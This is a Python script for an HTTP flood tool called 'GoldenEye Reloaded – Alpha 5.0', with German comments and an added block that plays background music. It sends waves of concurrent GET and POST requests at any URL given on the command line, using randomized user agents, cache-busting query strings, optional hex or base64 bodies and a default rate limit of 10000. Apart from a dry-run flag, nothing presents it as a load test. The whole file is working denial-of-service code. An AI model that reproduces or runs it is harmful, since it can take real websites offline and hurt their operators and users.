#!/usr/bin/env python3
import asyncio
import argparse
import logging
import random
import urllib.parse
import time
import json
import base64
from typing import Optional, Dict, Tuple, Any
import httpx

# ========== NEU: Musik im Hintergrund (nur diese 4 Zeilen + 2 kleine Blöcke) ==========
import pygame
import threading
import os

def start_background_music(mp3_path="goldeneye.mp3", volume=0.5):
    if not os.path.exists(mp3_path):
        print(f"[!] Musikdatei '{mp3_path}' nicht gefunden – starte ohne Musik.")
        return
    pygame.mixer.init(frequency=44100, size=-16, channels=2, buffer=512)
    pygame.mixer.music.set_volume(volume)
    pygame.mixer.music.load(mp3_path)
    pygame.mixer.music.play(-1)  # -1 = Endlosschleife

def stop_background_music():
    pygame.mixer.music.fadeout(500)  # sanft ausblenden
    pygame.mixer.quit()

# Starte Musik direkt beim Import (ganz oben im Script)
threading.Thread(
    target=start_background_music,
    args=("goldeneye.mp3", 0.6),  # Datei + Lautstärke (0.0 - 1.0)
    daemon=True
).start()
# ===============================================================================

try:
    from rich.console import Console
    from rich.table import Table
    RICH_AVAILABLE = True
except ImportError:
    Console = None
    Table = None
    RICH_AVAILABLE = False

console = Console() if RICH_AVAILABLE else None

# Default values
DEBUG = False
SSL_VERIFY = True
BANNER = "GoldenEye Reloaded – Alpha 5.0"

METHOD_GET = "get"
METHOD_POST = "post"
METHOD_RAND = "random"

DEFAULT_WORKERS = 50
DEFAULT_SOCKETS = 200
DEFAULT_RATE_LIMIT = 10000

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.10 Safari/605.1.15",
]

logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")
log = logging.getLogger(__name__)


# --------------------------------------------------------
# Helper encoders
# --------------------------------------------------------
def encode_hex(data: dict) -> str:
    raw = json.dumps(data).encode()
    return raw.hex()


def encode_base64(data: dict) -> str:
    raw = json.dumps(data).encode()
    return base64.b64encode(raw).decode()


# --------------------------------------------------------
# Main Engine
# --------------------------------------------------------
class GoldenEye:
    def __init__(
        self,
        url: str,
        workers: int,
        sockets: int,
        method: str,
        rate_limit: int,
        duration: Optional[int],
        enc_hex: bool,
        enc_b64: bool,
        dry_run: bool,
    ):
        self.url = url
        self.workers = workers
        self.sockets = sockets
        self.method = method
        self.rate_limit = max(1, rate_limit)
        self.duration = duration
        self.enc_hex = enc_hex
        self.enc_b64 = enc_b64
        self.dry_run = dry_run

        self.counter = [0, 0]  # success, fail
        self.latencies = []
        self.running = True
        self.start_time = 0

        parsed = urllib.parse.urlparse(url)
        self.base_url = f"{parsed.scheme}://{parsed.netloc}"
        self.path = parsed.path or "/"

        self.session: Optional[httpx.AsyncClient] = None

    async def __aenter__(self):
        self.start_time = time.time()
        if not self.dry_run:
            self.session = httpx.AsyncClient(
                base_url=self.base_url,
                verify=SSL_VERIFY,
                timeout=10,
                http2=True,
                limits=httpx.Limits(
                    max_keepalive_connections=self.sockets * 2,
                    max_connections=self.workers * self.sockets * 2,
                ),
            )
        return self

    async def __aexit__(self, *exc):
        self.running = False
        if self.session:
            await self.session.aclose()
        self.print_stats()
        # ========== NEU: Musik beim Beenden stoppen ==========
        stop_background_music()
        # =======================================================

    # ... (der gesamte Rest deines Codes bleibt 100 % unverändert) ...

    # --------------------------------------------------------
    # Request generator
    # --------------------------------------------------------
    def generate_request(self) -> Tuple[str, dict, Optional[str]]:
        q = f"?q={random.randint(10000, 99999)}"
        url_path = self.path + q

        headers = {
            "User-Agent": random.choice(USER_AGENTS),
            "Connection": "keep-alive",
            "Accept-Encoding": "gzip, deflate, br",
        }

        body = None
        method = (
            random.choice([METHOD_GET, METHOD_POST])
            if self.method == METHOD_RAND
            else self.method
        )

        if method == METHOD_POST:
            raw_body = {
                "payload": random.randint(1, 999999),
                "ts": int(time.time()),
            }
            headers["Content-Type"] = "application/json"

            if self.enc_hex:
                body = encode_hex(raw_body)
                headers["X-Data-Encoding"] = "hex"
            elif self.enc_b64:
                body = encode_base64(raw_body)
                headers["X-Data-Encoding"] = "base64"
            else:
                body = raw_body

        return url_path, headers, body

    # --------------------------------------------------------
    # Send request
    # --------------------------------------------------------
    async def strike(self, url_path, headers, body) -> bool:
        if self.dry_run:
            self.counter[0] += 1
            return True

        method = (
            random.choice([METHOD_GET, METHOD_POST])
            if self.method == METHOD_RAND
            else self.method
        )

        start = time.perf_counter()

        try:
            if method == METHOD_GET:
                r = await self.session.get(url_path, headers=headers)

            else:
                if isinstance(body, dict):
                    r = await self.session.post(url_path, headers=headers, json=body)
                else:
                    r = await self.session.post(url_path, headers=headers, content=body)

            latency = (time.perf_counter() - start) * 1000
            self.latencies.append(latency)

            if 200 <= r.status_code < 400:
                self.counter[0] += 1
                return True
            else:
                self.counter[1] += 1
                return False

        except Exception as e:
            log.debug(f"Request error: {e}")
            self.counter[1] += 1
            return False

    # --------------------------------------------------------
    async def worker(self):
        delay = 1 / self.rate_limit
        while self.running:
            tasks = []
            for _ in range(self.sockets):
                url_path, headers, body = self.generate_request()
                tasks.append(self.strike(url_path, headers, body))
            await asyncio.sleep(delay)
            await asyncio.gather(*tasks)

    # --------------------------------------------------------
    async def run(self):
        self.print_header()

        if self.dry_run:
            print("Dry-run aktiv.")
            await asyncio.sleep(1)
            return

        workers = [asyncio.create_task(self.worker()) for _ in range(self.workers)]

        try:
            if self.duration:
                await asyncio.wait(workers, timeout=self.duration)
            else:
                await asyncio.gather(*workers)
        except KeyboardInterrupt:
            print("\nAbgebrochen.")
        finally:
            self.running = False
            # ========== NEU: Auch bei Ctrl+C Musik stoppen ==========
            stop_background_music()
            # =======================================================

    # --------------------------------------------------------
    def print_header(self):
        if console:
            console.print(f"[bold green]{BANNER}[/bold green]")
            console.print(
                f"URL: [cyan]{self.url}[/cyan] | Workers: [magenta]{self.workers}[/magenta] | Sockets: {self.sockets}"
            )
            console.print(
                f"Mode: [yellow]{self.method.upper()}[/yellow] | Hex: {self.enc_hex} | Base64: {self.enc_b64}"
            )
        else:
            print(BANNER)

    # --------------------------------------------------------
    def print_stats(self):
        success, fail = self.counter
        total = success + fail
        elapsed = time.time() - self.start_time
        rps = total / elapsed if elapsed > 0 else 0

        if console and Table:
            table = Table(title="Final Stats")
            table.add_column("Metric")
            table.add_column("Value")
            table.add_row("Requests total", str(total))
            table.add_row("Success", str(success))
            table.add_row("Fail", str(fail))
            table.add_row("RPS", f"{rps:.2f}")
            if self.latencies:
                table.add_row("Avg Latency", f"{sum(self.latencies)/len(self.latencies):.2f} ms")
                table.add_row("Max Latency", f"{max(self.latencies):.2f} ms")
            console.print(table)
        else:
            print(f"Total: {total}, Success: {success}, Fail: {fail}, RPS: {rps:.2f}")


# --------------------------------------------------------
# CLI
# --------------------------------------------------------
async def main():
    p = argparse.ArgumentParser(description=BANNER)

    p.add_argument("url")
    p.add_argument("-w", "--workers", type=int, default=DEFAULT_WORKERS)
    p.add_argument("-s", "--sockets", type=int, default=DEFAULT_SOCKETS)
    p.add_argument("-m", "--method", choices=[METHOD_GET, METHOD_POST, METHOD_RAND], default="post")
    p.add_argument("-d", "--duration", type=int)
    p.add_argument("-r", "--rate-limit", type=int, default=DEFAULT_RATE_LIMIT)
    p.add_argument("--hex", action="store_true", help="Encode JSON body as HEX")
    p.add_argument("--base64", action="store_true", help="Encode JSON body as Base64")
    p.add_argument("--dry-run", action="store_true")

    a = p.parse_args()

    async with GoldenEye(
        url=a.url,
        workers=a.workers,
        sockets=a.sockets,
        method=a.method,
        rate_limit=a.rate_limit,
        duration=a.duration,
        enc_hex=a.hex,
        enc_b64=a.base64,
        dry_run=a.dry_run,
    ) as g:
        await g.run()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
    finally:
        # ========== Letzte Sicherheit: Musik auf jeden Fall stoppen ==========
        try:
            stop_background_music()
        except:
            pass
        # ===================================================================